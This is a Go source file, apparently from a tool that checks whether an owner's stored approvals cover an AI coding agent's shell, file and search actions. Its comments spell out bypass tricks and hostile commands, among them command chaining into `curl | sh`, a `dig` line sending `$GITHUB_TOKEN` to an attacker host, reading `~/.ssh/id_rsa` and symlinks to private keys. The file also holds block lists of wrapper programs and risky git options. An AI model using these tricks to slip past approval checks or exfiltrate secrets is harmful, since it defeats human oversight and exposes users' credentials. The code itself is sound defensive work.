func (rt *Runtime) setApprovalBridge(client AgentClient, runners map[string]AgentRunner, deps Deps) {
	s := rt.approvals()
	s.mu.Lock()
	defer s.mu.Unlock()
	s.client, s.runners, s.deps = client, runners, deps
}

// grantPrefixCovers: does a command-prefix grant cover this action? A bare HasPrefix let the prefix `git` cover
// `git -c core.sshCommand=... push`, `ls` cover `ls; curl x | sh` and `Edit /proj` cover `Edit /project2/x` or
// `Edit /proj/../etc/x`. The prefix now has to end on a word (or directory) boundary, and what follows it may not
// chain, pipe, redirect or expand another command.
// exactActionAllowed: the checks an exact grant (the whole action, or its hash) still gets. A Bash command: where it
// runs (placeAllowsBash). A file: where its path leads now (exactPathStays). Anything else is judged as the owner saw it.
func exactActionAllowed(place grantPlace, tool, text string) bool {
	switch tool {
	case "Bash":
		return placeAllowsBash(place, text)
	case "WebFetch", "WebSearch":
		return true
	}
	if tool == "Grep" || tool == "Glob" || tool == "LS" {
		return exactSearchStays(place, tool, text)
	}
	p, ok := strings.CutPrefix(text, tool+" ")
	if !ok || strings.HasPrefix(p, "{") {
		return true // a whole-input action (MCP tools): the input itself is what was approved
	}
	p = strings.TrimSpace(contentSuffix.ReplaceAllString(p, ""))
	return exactPathStays(place, filepath.FromSlash(p), fileEditTools[tool])
}

// exactSearchStays: an exact Grep, Glob or LS grant. Its path, when relative or missing, is where the session is now:
// unknown, it is not covered; known, the hook's read-tool rules apply to it (inside the project, or a file in a read
// folder; no tree walk outside the project; no `..` or absolute Glob pattern). A private path is never covered.
func exactSearchStays(place grantPlace, tool, text string) bool {
	input := map[string]any{}
	if raw, ok := strings.CutPrefix(text, tool+" "); ok {
		if json.Unmarshal([]byte(raw), &input) != nil {
			return false
		}
	} else if text != tool {
		return false
	}
	p, _ := input["path"].(string)
	if p != "" && privatePathWord(place, p) {
		return false
	}
	if p != "" && (filepath.IsAbs(p) || strings.HasPrefix(p, "~")) {
		// The owner saw this folder; a search of the whole disk, /home or a home folder (Claude's LS lists a tree too)
		// still reads too much.
		full := p
		if strings.HasPrefix(p, "~") {
			home, err := os.UserHomeDir()
			if err != nil || home == "" || p != "~" && !strings.HasPrefix(p, "~/") {
				return false
			}
			full = home + p[1:]
		}
		return readPathTooBroad(full) == ""
	}
	if place.cwd == "" || place.project == "" {
		return false
	}
	path := place.cwd
	if p != "" {
		path = filepath.Join(place.cwd, p)
	}
	if !insideDir(place.project, path) && (tool != "Grep" || isDirectory(path) || !readableBy(place.project, readDirsFor(place.project, place.strict), path)) {
		return false
	}
	if tool == "Glob" {
		pat, _ := input["pattern"].(string)
		if strings.ContainsAny(pat, "{}()\\") || globEscapes.MatchString(pat) || dotDotSegment.MatchString(pat) {
			return false
		}
	}
	return true
}

// placeAllowsBash: the checks that depend on where a command runs and what its paths lead to: a recursive search
// stays in the project, git runs in the project's own repository, and no word names a private path. An exact grant
// (`git log`, `rg password`) gets them too: run from another folder, the same text reads something else.
func placeAllowsBash(place grantPlace, text string) bool {
	text = strings.TrimSuffix(text, outsideSandboxTag)
	// Whitelist: an exact grant covers only text whose words the guard reads exactly as the shell does. Expansion
	// (`$`, backticks, `<(` `>(`), a backslash-newline or an unbalanced quote can turn the text into other words
	// (`$'\x63d'` is `cd`), so text holding any of them is not covered.
	if !shellTextReadable(text) {
		return false
	}
	// Every simple command in it (`ls && git -C /x log`), split at unquoted ; | & and newlines. After a `cd`, later
	// commands run in a folder the checks cannot know: not covered.
	parts, ok := splitShellQuoted(strings.TrimSuffix(text, outsideSandboxTag))
	if !ok || len(parts) == 0 {
		return false
	}
	for i, part := range parts {
		// The program as the shell sees it: quotes, escapes and leading assignments removed (`'cd'`, `c\d`,
		// `X=1 cd`). A wrapper (`timeout 5 git ...`, `env rg ...`), a group or negation (`( git log )`, `{ ...; }`,
		// `! x`) or a shell keyword (`if`, `while`, `for`...) hides the real program from the checks below: not
		// covered by an exact grant.
		words, ok := grantWords(part, false)
		if !ok {
			return false
		}
		for _, w := range words {
			if strings.HasPrefix(w, "GIT_") && strings.Contains(w, "=") {
				// GIT_DIR, GIT_WORK_TREE, GIT_CONFIG*, GIT_EXEC_PATH...: assigned, exported or passed to env, they
				// point git at another repository or program.
				return false
			}
		}
		for len(words) > 0 && assignmentWord.MatchString(words[0]) {
			words = words[1:]
		}
		if len(words) == 0 || words[0] == "" || strings.ContainsAny(words[0][:1], "({!") || shellKeywords[words[0]] {
			return false
		}
		prog := programName(words[0])
		if commandRunners[prog] {
			return false
		}
		if !simpleCommandPlaceAllowed(place, part) {
			return false
		}
		if i < len(parts)-1 {
			switch prog {
			case "cd", "pushd", "popd", "chdir":
				return false
			}
		}
	}
	return true
}

func simpleCommandPlaceAllowed(place grantPlace, text string) bool {
	all, ok := grantWords(text, true)
	if !ok {
		return false
	}
	at := 0
	for at < len(all) && assignmentWord.MatchString(all[at]) {
		at++
	}
	if at >= len(all) {
		return false
	}
	prog := programName(all[at])
	if recursiveSearch(prog, all[at+1:]) && (followsLinks(prog, all[at+1:]) || !searchStaysInProject(place, prog, all[at+1:])) {
		return false
	}
	if prog == "git" && !gitRunsInProject(place, all[at:]) {
		return false
	}
	pats := searchPatternWords(prog, all[at+1:])
	exactGitSub := ""
	if prog == "git" {
		exactGitSub = gitSubcommand(all[at:])
	}
	for i, w := range all[at+1:] {
		if pats[i] {
			if privateWord(place, w, true) {
				return false
			}
			continue
		}
		if writesProtected(place, prog, exactGitSub, w) {
			return false
		}
		for _, tok := range optionTokens(w) {
			if privatePathWord(place, tok) {
				return false
			}
		}
	}
	return true
}

// shellTextReadable: a positive whitelist of text whose words the guard reads exactly as the shell does. Outside
// quotes only shellPlainChar, whitespace and the separators `&&`, `||`, `;`, `|` and a newline; anything else (`<`,
// `>`, `*`, `?`, `[`, `]`, `{`, `}`, `#`, `!`, `^`, `&` alone, `(`, `)`, `$`, a backquote, a backslash) refuses, and
// so does an unquoted `=` that starts a word or follows another `=` (zsh expands `=ls` to a program's path, and
// `a==ls` too with MAGIC_EQUAL_SUBST); `=` elsewhere in a word (`--format=%h`) is fine.
// Inside double quotes anything but `$`, a backquote or a backslash; inside single quotes anything. The portal
// mirrors this rule.
func shellTextReadable(s string) bool {
	rs := []rune(s)
	var quote rune
	for i := 0; i < len(rs); i++ {
		r := rs[i]
		switch {
		case quote == '\'':
			if r == '\'' {
				quote = 0
			}
		case quote == '"':
			switch r {
			case '"':
				quote = 0
			case '$', '`', '\\':
				return false
			}
		case r == '\'' || r == '"':
			quote = r
		case r == '=' && (i == 0 || strings.ContainsRune(" \t\n;|&=", rs[i-1])):
			return false
		case shellPlainChar(r), r == ' ', r == '\t', r == '\n', r == ';':
		case r == '|':
			if i+1 < len(rs) && rs[i+1] == '|' {
				i++
			}
		case r == '&':
			if i+1 >= len(rs) || rs[i+1] != '&' {
				return false // `&` alone runs in the background; `|&` and `&>` redirect
			}
			i++
		default:
			return false
		}
	}
	return quote == 0
}

// shellPlainChar: the characters an exact grant may hold outside quotes, besides whitespace and separators:
// [A-Za-z0-9_./:=@%+,~-].
func shellPlainChar(r rune) bool {
	return r >= 'a' && r <= 'z' || r >= 'A' && r <= 'Z' || r >= '0' && r <= '9' || strings.ContainsRune("_./:=@%+,~-", r)
}

// shellKeywords: words that start a compound command when they come first.
var shellKeywords = map[string]bool{"if": true, "then": true, "else": true, "elif": true, "fi": true, "do": true,
	"done": true, "while": true, "until": true, "for": true, "case": true, "esac": true, "select": true,
	"function": true, "[[": true, "]]": true, "coproc": true, "time": true, "}": true, ")": true}

// commandRunners: programs that run another program named in their arguments.
var commandRunners = map[string]bool{"env": true, "xargs": true, "sudo": true, "doas": true, "eval": true, "exec": true,
	"nohup": true, "time": true, "timeout": true, "nice": true, "command": true, "builtin": true, "watch": true,
	"setsid": true, "flock": true, "strace": true, "ltrace": true, "script": true, "su": true, "runuser": true,
	"chroot": true, "unshare": true, "nsenter": true, "stdbuf": true, "taskset": true, "ionice": true, "rlwrap": true,
	"xvfb-run": true, "dbus-launch": true, "parallel": true, "caffeinate": true, "chrt": true, "prlimit": true,
	"systemd-run": true, "firejail": true, "bwrap": true, "unbuffer": true, "faketime": true, "torsocks": true,
	"proxychains": true, "proxychains4": true, "catchsegv": true, "valgrind": true, "busybox": true}

// exactPathStays: does the file an exact grant names still lead where it did? A link put in its place
// (`notes.txt -> ~/.ssh/id_ed25519`) is judged as its target: it must stay in the folder that holds the file and not
// be a secret, and a link elsewhere on the way must not make a private path of a plain one.
// edit: the grant changes the file, which must not be a protected one (protectedProjectPath), wherever it leads.
func exactPathStays(place grantPlace, p string, edit bool) bool {
	if !filepath.IsAbs(p) {
		if place.cwd == "" {
			return false
		}
		p = joinRaw(place.cwd, p)
	}
	// Outside the project a `..` is not followed at all; inside it, it is followed as the kernel does (physicalClean).
	// Inside it, a `..` that follows a link (so the file is not the one the approved text names) is refused too.
	if hasDotDot(p) && (!insideDir(place.project, p) || physicalClean(p) != filepath.Clean(p)) {
		return false
	}
	if edit && protectedProjectPath(place.project, place.cwd, p) {
		return false
	}
	lex := filepath.Clean(p)
	rt, err := resolvedOrParent(lex)
	if err != nil {
		return false
	}
	if rt == lex {
		return true
	}
	// A link must not make a secret of a plain path. Inside the project (where a dotfile is not a secret) the target is
	// judged below, whatever the link is called.
	_, rRel, inside := projectRels(place, lex, rt)
	if !inside && sensitiveReadPath(rt) && !sensitiveReadPath(lex) {
		return false
	}
	rDir, err := resolvedOrParent(filepath.Dir(lex))
	if err != nil {
		return false
	}
	// A link on a folder below the project root (`sub -> ~` under `Write /proj/sub/.bashrc`) moves the file
	// elsewhere, whatever it is called: refused. Links above the root (a linked /home or ~/Projects, macOS's /private)
	// are the machine's layout. Outside the project, the file's own folder is the root.
	anchor := filepath.Dir(lex)
	if place.project != "" {
		roots := []string{filepath.Clean(place.project)}
		if r, err := filepath.EvalSymlinks(place.project); err == nil {
			roots = append(roots, r)
		}
		for _, root := range roots {
			if insideDirLexical(lex, root) {
				anchor = root
				break
			}
		}
	}
	rA, err := resolvedOrParent(anchor)
	if err != nil {
		return false
	}
	relDir, err := filepath.Rel(anchor, filepath.Dir(lex))
	if err != nil || rDir != filepath.Join(rA, relDir) {
		return false
	}
	if rt == filepath.Join(rDir, filepath.Base(lex)) {
		return true
	}
	rel, err := filepath.Rel(rDir, rt)
	if err != nil || rel == "." || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || filepath.IsAbs(rel) {
		return false
	}
	// Inside the project (as spelled and where it leads) only a secret-shaped target is refused, not a dotfile.
	if inside {
		return !projectSecretPath(rRel) && !systemFolderRefused(rt, projectRoot(place))
	}
	for _, seg := range strings.Split(filepath.ToSlash(rel), "/") {
		if dotSegment(seg) || privateName(strings.ToLower(seg)) {
			return false
		}
	}
	return !sensitivePathBelow(rt, rDir)
}

// grantPlace: where the command runs: the bound project's root and the hook's working folder (empty when unknown).
// strict: the agent's strict override is on (read folders do not apply).
type grantPlace struct {
	project, cwd string
	strict       bool
}

func grantPrefixCovers(place grantPlace, tool, pattern, text string) bool {
	if tool == "Bash" {
		// The stored pattern is trimmed; a command may start with spaces or tabs the shell ignores.
		pattern, text = strings.TrimLeft(pattern, " \t"), strings.TrimLeft(text, " \t")
	}
	if pattern == "" || !strings.HasPrefix(text, pattern) {
		return false
	}
	// The exact action: what it says is what the owner saw, but not where it runs or where its files lead now.
	if text == pattern {
		return exactActionAllowed(place, tool, text)
	}
	// A grant already on file for a bare shell, interpreter, wrapper or git covers only that exact text.
	if tool == "Bash" && BroadGrantPrefix(pattern) != "" {
		return text == pattern
	}
	// A prefix that itself chains or redirects (`ls; rm `) is not a command prefix: covered only exactly.
	if tool == "Bash" && (strings.ContainsAny(pattern, "\n\r;&|`<>(") || strings.Contains(pattern, "${") || strings.Contains(pattern, "$[")) {
		return text == pattern
	}
	if tool != "Bash" {
		pp, ok1 := strings.CutPrefix(pattern, tool+" ")
		tp, ok2 := strings.CutPrefix(text, tool+" ")
		// A whole-input action (a tool with neither a path nor a URL) is granted exactly, never by prefix: a Glob,
		// Grep or LS action (wholeInputTools) is its JSON input, so a folder grant (`LS /etc/`) never covers one.
		// A path-prefix grant covers any content under it: drop the edit's own content tag (only that exact
		// suffix, only on a file edit) before comparing paths.
		// A pattern that is itself a content-bound edit covers only that exact edit.
		if contentSuffix.MatchString(pp) {
			return text == pattern
		}
		if fileEditTools[tool] && ok1 && ok2 {
			tp = contentSuffix.ReplaceAllString(tp, "")
		}
		// A search query is free text, not a path: covered only exactly.
		if tool == "WebSearch" {
			return text == pattern
		}
		// A URL is compared as a path below; percent-encoding or backslashes could spell a `..` that only the fetcher
		// decodes (`/docs/%2e%2e/admin`), so a URL holding them is covered only exactly.
		if tool == "WebFetch" && strings.ContainsAny(tp, "%\\") {
			return text == pattern
		}
		if ok1 && ok2 && !strings.HasPrefix(tp, "{") && !strings.HasPrefix(pp, "{") {
			// A path with `..` is covered by no path grant but its exact one: cleaned lexically it could leave a
			// linked folder unseen (`Read /proj/` and /proj/cur/../x).
			if tool != "WebFetch" && hasDotDot(tp) {
				return false
			}
			pp = path.Clean(strings.ReplaceAll(strings.TrimSpace(pp), `\`, "/"))
			tp = path.Clean(strings.ReplaceAll(strings.TrimSpace(tp), `\`, "/"))
			if tp == pp {
				return tool == "WebFetch" || exactPathStays(place, filepath.FromSlash(tp), fileEditTools[tool])
			}
			below, ok := strings.CutPrefix(tp, strings.TrimRight(pp, "/")+"/")
			if !ok {
				return false
			}
			// A folder grant on file that is too broad or inside a protected system folder (`Read /`,
			// `Read /home/alice/`, `Read /proc/self/`) covers nothing below it, as it would not be granted now.
			if pathGrantTools[tool] && (readPathTooBroad(filepath.FromSlash(pp)) != "" || grantFolderRefused(filepath.FromSlash(pp))) {
				return false
			}
			// A folder grant never reaches a dotfile, dot-folder or secret-shaped name below it (`.env`, `.git/config`,
			// `tls/server.key`); a file path grant covers only that file. Inside the project (as spelled and where it
			// leads) a dotfile is an ordinary file (`.github/workflows/ci.yml`): only Git metadata, a credential store or a
			// secret name below the granted folder is refused (projectFolderGrantSecret).
			if fileEditTools[tool] && protectedProjectPath(place.project, place.cwd, filepath.FromSlash(tp)) {
				return false // an instruction, hook or auto-run file, or the Share2Us config: never by a grant
			}
			if tool != "WebFetch" {
				// Where it leads: a link in the folder (`notes -> ~/.ssh/id_ed25519`) is its target, which must stay
				// inside the resolved folder and pass the same checks.
				rt, err1 := resolvedOrParent(filepath.FromSlash(tp))
				rp, err2 := resolvedOrParent(filepath.FromSlash(pp))
				if err1 != nil || err2 != nil {
					return false
				}
				rbelow, err := filepath.Rel(rp, rt)
				if err != nil || rbelow == ".." || strings.HasPrefix(rbelow, ".."+string(filepath.Separator)) || filepath.IsAbs(rbelow) {
					return false
				}
				if lRel, rRel, inside := projectRels(place, filepath.FromSlash(tp), rt); inside {
					// (A project inside a refused system folder: grantFolderRefused refused the grant above.)
					return !projectFolderGrantSecret(lRel, rRel, below, rbelow)
				}
				for _, seg := range strings.Split(below, "/") {
					if dotSegment(seg) || privateName(strings.ToLower(seg)) {
						return false
					}
				}
				// ...nor a path a read folder refuses (`Read /etc/` never reaches /etc/ssh/ssh_host_ed25519_key).
				if sensitivePathBelow(filepath.FromSlash(tp), filepath.FromSlash(pp)) {
					return false
				}
				for _, seg := range strings.Split(filepath.ToSlash(rbelow), "/") {
					if dotSegment(seg) || privateName(strings.ToLower(seg)) {
						return false
					}
				}
				if sensitivePathBelow(rt, rp) {
					return false
				}
			}
			return true
		}
		return text == pattern
	}
	rest := text[len(pattern):]
	// The whole command passes the same whitelist as an exact grant (no zsh `^` or `=word` glob through the rest).
	if !shellTextReadable(text) {
		return false
	}
	if rest == "" {
		return placeAllowsBash(place, text)
	}
	last := pattern[len(pattern)-1]
	if last != ' ' && last != '\t' && last != '/' && rest[0] != ' ' && rest[0] != '\t' {
		return false
	}
	if strings.ContainsAny(rest, "\n\r;&|`<>(") {
		return false
	}
	// Any `$` expands (unquoted or in double quotes): `dig $GITHUB_TOKEN.attacker.example` sends a secret out.
	if strings.Contains(rest, "$") {
		return false
	}
	// `bash scripts/a/../../x.sh` starts inside the granted folder and leaves it.
	if dotDotSegment.MatchString(rest) {
		return false
	}
	// What follows the prefix may not expand (globs, braces) and must parse cleanly; its words may not climb out.
	restWords, ok := grantWords(rest, false)
	if !ok {
		return false
	}
	for _, w := range restWords {
		if dotDotSegment.MatchString(w) {
			return false
		}
	}
	// Options are judged on the words the program will receive, quotes and escapes removed (`sort "-o" f`,
	// `sort \-o f`), split from the WHOLE command: the shell joins the prefix's last word and the first word after it
	// (`git -C ./` + `repo clone -qc ...` is `-C ./repo`, then `clone`).
	all, ok := grantWords(text, true)
	if !ok {
		return false
	}
	at := 0
	for at < len(all) && assignmentWord.MatchString(all[at]) {
		at++ // leading NAME=value assignments are not the program
	}
	if at >= len(all) {
		return false
	}
	prog := programName(all[at])
	// A recursive search (rg, grep -r, ls -R...) covers only folders inside the project.
	if recursiveSearch(prog, all[at+1:]) && (followsLinks(prog, all[at+1:]) || !searchStaysInProject(place, prog, all[at+1:])) {
		return false
	}
	// git: only in the project's own repository (no -C elsewhere, no nested or bare repository the agent made).
	if prog == "git" && !gitRunsInProject(place, all[at:]) {
		return false
	}
	gitSub := ""
	if prog == "git" {
		gitSub = gitSubcommand(all[at:])
	}
	pats := searchPatternWords(prog, all[at+1:])
	for i, w := range all[at+1:] {
		// A command that writes may not name a protected file (`cp x .claude/settings.json`, `tee CLAUDE.md`).
		if !pats[i] && writesProtected(place, prog, gitSub, w) {
			return false
		}
		for _, tok := range optionTokens(w) {
			// A private path as an argument or an option's value (`cat ~/.ssh/id_rsa`, `grep --file=.env`); a search's
			// pattern is not a path, so only the secret-path rules apply to it.
			if privateWord(place, tok, pats[i]) {
				return false
			}
			if blockedOption(tok, programOptions) {
				return false
			}
			// A list of files read from a file (`wc --files0-from=list`, `cat --files-from list`) can name any file.
			if fileListOption(prog, tok) {
				return false
			}
			// git options whose value is a program to run, on any subcommand (`git fetch --upload-pack=...`).
			if prog == "git" && (strings.HasPrefix(tok, "-c") || blockedOption(tok, gitProgramOptions)) {
				return false
			}
			if re := shortWriteFlag[prog]; re != nil && re.MatchString(tok) {
				return false
			}
			if blockedOption(tok, programLongOptions[prog]) {
				return false
			}
			// go build flags whose value names a program, linker or file to compile with (`-ldflags=-extld=/tmp/x`).
			if prog == "go" && blockedOption(tok, goBuildOptions) {
				return false
			}
			// git archive -o/--output writes the archive anywhere.
			if prog == "git" && (gitSub == "archive" || gitSub == "format-patch") && gitShortArchiveOut.MatchString(tok) {
				return false
			}
			// git rebase -x and git difftool -x run a command.
			if prog == "git" && (gitSub == "rebase" || gitSub == "difftool") && gitShortExec.MatchString(tok) {
				return false
			}
			// git short options that run a program: `git grep -O<pager>` (any subcommand: elsewhere -O only names an
			// order file), and -u (--upload-pack) on the subcommands that fetch.
			// A cluster holding c (`git clone -qc core.sshCommand=x`) is --config there; a bare -c is refused above.
			if prog == "git" && (gitShortPager.MatchString(tok) || gitFetching[gitSub] && (gitShortUpload.MatchString(tok) || gitShortConfig.MatchString(tok))) {
				return false
			}
		}
	}
	return true
}

// privatePathWord: a word (or what follows an `=` in it) that names a private path: a dot-segment (`.ssh`, `.env`,
// `~/.config`), a secret-shaped name (privateName), another user's home (`~root`), or a path sensitiveReadPath refuses
// (a leading ~ is the daemon user's home), or an absolute folder too broad for a read folder (ReadPathRefused: `/`,
// a home folder). Best-effort: it catches the usual spellings, not every way to name a file.
func privatePathWord(place grantPlace, w string) bool {
	return privateWord(place, w, false)
}

// privateWord is privatePathWord; for a search's pattern word (searchPatternWords) the private-name and dot-segment
// rules are skipped (`grep -n ".env" Makefile`, `rg credentials docs/`), as it names no file.
func privateWord(place grantPlace, w string, pattern bool) bool {
	cands := []string{w}
	for i := 0; i < len(w); i++ {
		if w[i] == '=' {
			cands = append(cands, w[i+1:])
		}
	}
	for _, c := range cands {
		if c == "" {
			continue
		}
		if strings.HasPrefix(c, "~") {
			if c != "~" && !strings.HasPrefix(c, "~/") {
				return true // ~user: another user's home
			}
			home, err := os.UserHomeDir()
			if err != nil || home == "" {
				return true
			}
			c = home + c[1:]
		}
		// Inside the project, a path is judged from the project root (a project may itself live below a dot-folder,
		// `/repo/.claude/worktrees/wt`), by where it leads: a link committed in the project (`keys -> ~/.ssh`) is
		// judged as its target, outside.
		r, resolved := resolvedFrom(place, c)
		whole := false
		if !resolved && place.cwd == "" && place.project != "" && !filepath.IsAbs(c) {
			// The folder is unknown: the path is resolved from the project root but judged whole, as outside it.
			if rr, err := resolvedOrParent(filepath.Join(place.project, c)); err == nil {
				r, resolved, whole = rr, true, true
			}
		}
		if resolved && !whole && !strings.HasPrefix(c, "-") {
			if rel, inside := relInProject(place, r); inside {
				if pattern {
					continue
				}
				// Inside the project a dotfile is an ordinary file (`git add .gitignore`); a secret-shaped one is not, nor
				// a file in a refused system folder the project sits in.
				if rel != "." && projectSecretPath(rel) || systemFolderRefused(r, projectRoot(place)) {
					return true
				}
				continue
			}
		}
		// Outside the project (or where the folder is unknown): the spelling and the target, whole; a `..` is not
		// followed there at all (after a folder link it leaves the link's target, not the folder it is named in).
		if hasDotDot(c) {
			return true
		}
		// Segments are split at `/` only: a backslash here is a literal character (`grep 'a\.b'`), not a separator.
		for _, seg := range strings.Split(c, "/") {
			if !pattern && (dotSegment(seg) || privateName(strings.ToLower(seg))) {
				return true
			}
		}
		if filepath.IsAbs(c) {
			// A secret path. A folder too broad to name (`/`, `/home`, a home folder) is fine to list or size
			// (`ls /home/alice`, `df -h /`); a recursive search stays inside the project (searchStaysInProject).
			if sensitiveReadPath(filepath.Clean(c)) {
				return true
			}
		} else if strings.ContainsAny(c, "/\\") && sensitiveReadPath(filepath.Clean(c)) {
			return true
		}
		if resolved && !strings.HasPrefix(c, "-") {
			for _, seg := range strings.Split(filepath.ToSlash(r), "/") {
				if !pattern && dotSegment(seg) {
					return true
				}
			}
			if sensitiveReadPath(r) {
				return true
			}
		}
	}
	return false
}

// resolvedFrom: path p (relative to the command's folder, or absolute) with its symlinks followed; ok=false for a
// relative path when the folder is unknown (a hosted session's permission prompt carries none: the project root is
// not assumed), or when the path cannot be resolved.
func resolvedFrom(place grantPlace, p string) (string, bool) {
	if !filepath.IsAbs(p) {
		if place.cwd == "" {
			return "", false
		}
		p = joinRaw(place.cwd, p)
	}
	r, err := resolvedOrParent(p)
	return r, err == nil
}

// relInProject: resolved path r as a path from the project's resolved root, when it is inside the project.
// projectRoot: the bound project's root with its links followed (as relInProject compares it).
func projectRoot(place grantPlace) string {
	if r, err := filepath.EvalSymlinks(place.project); err == nil {
		return r
	}
	return filepath.Clean(place.project)
}

// projectRels: a path's place in the project, as spelled (lex) and where it leads (r, resolved); inside is false
// when either form is outside it. Inside the project a dotfile is an ordinary file (projectSecretPath).
func projectRels(place grantPlace, lex, r string) (lRel, rRel string, inside bool) {
	rRel, ok := relInProject(place, r)
	if !ok {
		return "", "", false
	}
	roots := []string{filepath.Clean(place.project)}
	if root, err := filepath.EvalSymlinks(place.project); err == nil {
		roots = append(roots, root)
	}
	for _, root := range roots {
		lRel, err := filepath.Rel(root, filepath.Clean(lex))
		if err != nil || lRel == ".." || strings.HasPrefix(lRel, ".."+string(filepath.Separator)) || filepath.IsAbs(lRel) {
			continue
		}
		return lRel, rRel, true
	}
	return "", "", false
}

// projectFolderGrantSecret: a path-tool folder grant inside the project reaches a path (lRel, rRel from the project
// root; below and rbelow from the granted folder, as spelled and resolved) only when no form is Git metadata or in a
// credential store, anywhere in the path, and no secret name lies below the granted folder (secretNames): the owner
// who granted `src/secrets/` named that folder.
func projectFolderGrantSecret(lRel, rRel, below, rbelow string) bool {
	for _, rel := range []string{lRel, rRel} {
		for _, part := range strings.Split(strings.ToLower(filepath.ToSlash(rel)), "/") {
			if gitMetadataSegment(part) || secretStoreDir(part) {
				return true
			}
		}
	}
	return secretNames(strings.ToLower(filepath.ToSlash(below))) || secretNames(strings.ToLower(filepath.ToSlash(rbelow)))
}

// projectRootUsable: the bound project may use the in-project rules (where a dotfile is an ordinary file). A project
// that is the disk, /home, a home folder or an ancestor of one (readPathTooBroad), or that holds Share2Us's own state,
// is judged by the outside rules instead.
func projectRootUsable(project string) bool {
	if readPathTooBroad(project) != "" {
		return false
	}
	forms := []string{filepath.Clean(project)}
	if r, err := filepath.EvalSymlinks(project); err == nil {
		forms = append(forms, r)
	}
	for _, f := range forms {
		pf := strings.TrimRight(strings.ToLower(filepath.ToSlash(f)), "/")
		for _, d := range share2usStateDirs() {
			if d == pf || strings.HasPrefix(d, pf+"/") {
				return false
			}
		}
	}
	return true
}

func relInProject(place grantPlace, r string) (string, bool) {
	if place.project == "" || !projectRootUsable(place.project) {
		return "", false
	}
	root, err := filepath.EvalSymlinks(place.project)
	if err != nil {
		return "", false
	}
	rel, err := filepath.Rel(root, r)
	if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || filepath.IsAbs(rel) {
		return "", false
	}
	return rel, true
}

// recursiveSearch: does this invocation walk folders? rg, fd, tree, du, ag and ack do by default; grep with -r, -R,
// --recursive or -d recurse; ls with -R.
func recursiveSearch(prog string, args []string) bool {
	switch prog {
	case "rg", "fd", "fdfind", "tree", "du", "ag", "ack", "rgrep":
		return true
	case "grep", "egrep", "fgrep":
		for i, a := range args {
			if grepRecursive.MatchString(a) || strings.HasPrefix(a, "--") && blockedOption(a, []string{"recursive", "dereference-recursive"}) {
				return true
			}
			// -d/--directories ACTION, where grep accepts any unambiguous abbreviation (`-d rec`, `--dir=rec`): only
			// read and skip do not recurse; any other value counts as recursive.
			if v, ok := grepDirectoriesValue(args, i); ok && !grepDirectoriesSafe(v) {
				return true
			}
		}
	case "ls":
		for _, a := range args {
			if lsRecursive.MatchString(a) || strings.HasPrefix(a, "--") && blockedOption(a, []string{"recursive"}) {
				return true
			}
		}
	}
	return false
}

// grepDirectoriesValue: the ACTION given to grep's -d/--directories at args[i], attached (`-drec`, `-sdrec`,
// `--dir=rec`) or as the next word; ok=false when args[i] is not that option.
func grepDirectoriesValue(args []string, i int) (string, bool) {
	a := args[i]
	next := func() string {
		if i+1 < len(args) {
			return args[i+1]
		}
		return ""
	}
	if long, ok := strings.CutPrefix(a, "--"); ok {
		name, val, eq := strings.Cut(long, "=")
		if !blockedOption("--"+name, []string{"directories"}) {
			return "", false
		}
		if eq {
			return val, true
		}
		return next(), true
	}
	if m := grepDirShort.FindStringSubmatch(a); m != nil {
		if m[1] != "" {
			return m[1], true
		}
		return next(), true
	}
	return "", false
}

// grepDirectoriesSafe: read or skip, or an abbreviation of one that cannot mean recurse (`rea`, `s`).
func grepDirectoriesSafe(v string) bool {
	return v != "" && (strings.HasPrefix("skip", v) || len(v) >= 3 && strings.HasPrefix("read", v))
}

// fileListOption: an option that reads the names of the files to use from a file (`wc --files0-from=list`,
// `tar --files-from`), with any abbreviation getopt accepts (`--files0`, `--files`): the list can name any file.
// rg's own `--files` only lists files (rg takes no abbreviations and has no file-list option).
func fileListOption(prog, tok string) bool {
	if prog == "rg" && tok == "--files" {
		return false
	}
	return strings.HasPrefix(tok, "--") && blockedOption(tok, []string{"files0-from", "files-from"})
}

// followsLinks: does this recursive search follow symlinks (out of the project through a committed link)? grep -R
// and --dereference-recursive, rg/fd -L and --follow, tree -l, du/ls -L and --dereference, ag -f, ack --follow.
func followsLinks(prog string, args []string) bool {
	long := func(a string, names ...string) bool { return strings.HasPrefix(a, "--") && blockedOption(a, names) }
	for _, a := range args {
		short := strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--")
		switch prog {
		case "grep", "egrep", "fgrep", "rgrep":
			if short && strings.Contains(a[1:], "R") || long(a, "dereference-recursive") {
				return true
			}
		case "rg", "fd", "fdfind":
			if short && strings.Contains(a[1:], "L") || long(a, "follow") {
				return true
			}
		case "tree":
			if short && strings.Contains(a[1:], "l") {
				return true
			}
		case "du", "ls":
			if short && strings.Contains(a[1:], "L") || long(a, "dereference") {
				return true
			}
		case "ag":
			if short && strings.Contains(a[1:], "f") || long(a, "follow") {
				return true
			}
		case "ack":
			if long(a, "follow") {
				return true
			}
		}
	}
	return false
}

var (
	grepDirShort  = regexp.MustCompile(`^-[A-Za-z0-9]*?d(.*)$`)
	grepRecursive = regexp.MustCompile(`^-[A-Za-z0-9]*[rR]`)
	lsRecursive   = regexp.MustCompile(`^-[A-Za-z0-9]*R`)
)

// searchStaysInProject: a recursive search walks only folders inside the project: every path argument (and the
// working folder, for a search with none) resolves inside it.
func searchStaysInProject(place grantPlace, prog string, args []string) bool {
	// Where the search runs must be known: with no folder, no recursive search is covered.
	base := place.cwd
	if place.project == "" || base == "" || !insideDir(place.project, base) {
		return false
	}
	inside := func(a string) bool {
		if strings.HasPrefix(a, "~") {
			return false
		}
		p := a
		if !filepath.IsAbs(p) {
			p = joinRaw(base, p)
		}
		return insideDir(place.project, p)
	}
	// A search's pattern (`rg /api/v1 src`) is not a folder it walks.
	pats := searchPatternWords(prog, args)
	for i, a := range args {
		if pats[i] {
			continue
		}
		if strings.HasPrefix(a, "-") {
			// A list of paths read from a file (`du --files0-from=list`) can name any folder.
			if fileListOption(prog, a) {
				return false
			}
			// An option's value can be a search root too (`fd --base-directory=/x`, `fd --search-path=/x`): every
			// value after `=` must resolve inside the project. Word values (`--color=auto`, `--max-depth=1`) do.
			if _, v, ok := strings.Cut(a, "="); ok && v != "" && !inside(v) {
				return false
			}
			continue
		}
		if !inside(a) {
			return false
		}
	}
	return true
}

// grantWords splits s into shell words with quote removal: '...' is literal, "..." keeps all but \ before
// " \ ` $, and an unquoted backslash escapes the next character. ok=false on an unterminated quote or a trailing
